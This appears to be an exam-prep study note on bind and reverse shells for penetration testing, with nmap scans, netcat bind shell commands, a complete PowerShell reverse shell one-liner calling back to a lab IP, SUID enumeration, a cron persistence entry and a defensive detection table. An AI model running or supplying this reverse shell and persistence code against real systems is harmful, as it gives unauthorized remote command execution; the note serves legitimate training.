```markdown
---
tags:
  - cpts
  - penetration-testing
  - shell-basics
date: "2023-10-18"
status: complete
difficulty: intermediate
---

# Shell Basics

> **🎯 Objective:** Understand the fundamentals of bind and reverse shells, including their setup, usage, and security considerations.

---

## 📋 Overview

In penetration testing, establishing a shell on a target system is crucial for maintaining access and executing commands. This document covers the basics of bind shells and reverse shells, which are primary methods for establishing shell connections.

**Key Concepts:**
- Bind Shells
- Reverse Shells
- Netcat (nc)
- PowerShell

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sS -p- <target_ip>
```

### Service-Specific Enumeration
```bash
nmap -sV --script=ftp-vsftpd-backdoor.nse <target_ip> -p21
```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Open ports without proper firewall rules | Exposure to unauthorized access | High |
| Services running on common ports (80, 443) | Potential for reverse shell exploitation | Medium |
| Unrestricted outbound connections | Easier to establish reverse shells | Low |

### Misconfiguration Checklist
- [ ] Open ports without proper firewall rules
- [ ] Services running on common ports
- [ ] Unrestricted outbound connections

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Bind Shell
```bash
# Server (Target) - Start Netcat listener
nc -lvnp 7777

# Client (Attack Box) - Connect to listener
nc -nv <target_ip> 7777
```

### Attack Vector 2: Reverse Shell
```powershell
$LHOST = "10.10.14.55"; $LPORT = 7777; $TCPClient = New-Object Net.Sockets.TCPClient($LHOST, $LPORT); $NetworkStream = $TCPClient.GetStream(); $StreamReader = New-Object IO.StreamReader($NetworkStream); $StreamWriter = New-Object IO.StreamWriter($NetworkStream); $StreamWriter.AutoFlush = $true; $Buffer = New-Object System.Byte[] 1024; while ($TCPClient.Connected) { while ($NetworkStream.DataAvailable) { $RawData = $NetworkStream.Read($Buffer, 0, $Buffer.Length); $Code = ([text.encoding]::UTF8).GetString($Buffer, 0, $RawData -1) }; if ($TCPClient.Connected -and $Code.Length -gt 1) { $Output = try { Invoke-Expression ($Code) 2>&1 } catch { $_ }; $StreamWriter.Write("$Output`n"); $Code = $null } }; $TCPClient.Close(); $NetworkStream.Close(); $StreamReader.Close(); $StreamWriter.Close()
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
# Check for writable directories
find / -writable -type d 2>/dev/null

# Elevate privileges using SUID binaries
find / -perm -u=s -type f 2>/dev/null
```

### Persistence & Lateral Movement
```bash
# Add cron job for persistence
crontab -l > /tmp/crontab.txt; echo "* * * * * /bin/bash -c 'whoami && id'" >> /tmp/crontab.txt; crontab /tmp/crontab.txt

# Use SSH keys for lateral movement
ssh-copy-id <target_user>@<target_ip>
```

---

## 🗺️ Exam Mental Model

```text
Shell Basics
├── Bind Shells
│   ├── Listener Requirement
│   ├── Firewall Restrictions
│   └── Netcat Usage
└── Reverse Shells
    ├── Firewall Evasion
    ├── Common Ports
    └── PowerShell Payloads
```

> [!SUCCESS] Shell Basics Rule of Thumb
> Use reverse shells over bind shells when possible due to better firewall evasion.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Bind Shells | Monitor for unusual listeners on target systems | Implement strict inbound firewall rules |
| Reverse Shells | Monitor outbound traffic for suspicious connections | Use deep packet inspection (DPI) and EDR tools |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Bind shells require a listener on the target system, while reverse shells initiate from the target.
> 2. Common ports like 80, 443 are less likely to be blocked for outbound connections.
> 3. PowerShell is commonly used in Windows environments for reverse shell payloads.

---

## 🔗 Related Topics

- [[Port Scanning Techniques]]
- [[Firewall Configuration]]
- [[PowerShell Exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: Shell Basics
- [ ] CTF Challenge: Reverse Shell Payloads
- [ ] Reproduce bind shell without tools
```

This structured format ensures all critical information is captured and organized for exam preparation.